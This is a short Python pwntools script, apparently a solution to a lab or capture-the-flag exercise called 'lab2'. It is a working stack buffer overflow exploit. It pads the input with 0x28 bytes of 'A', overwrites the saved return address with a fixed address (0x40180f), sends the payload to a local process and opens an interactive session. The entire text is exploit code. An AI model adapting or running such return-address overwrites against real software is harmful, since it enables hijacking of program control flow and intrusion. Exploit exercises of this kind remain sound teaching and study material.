from pwn import *

offset = 0x20 + 0x8
print(offset)
return_addr = p64(0x000000000040180f)
p = process("./lab2")

padding = b'A' * offset
payload = padding + return_addr

p.recvuntil(b':')
p.sendline(payload)
p.interactive()
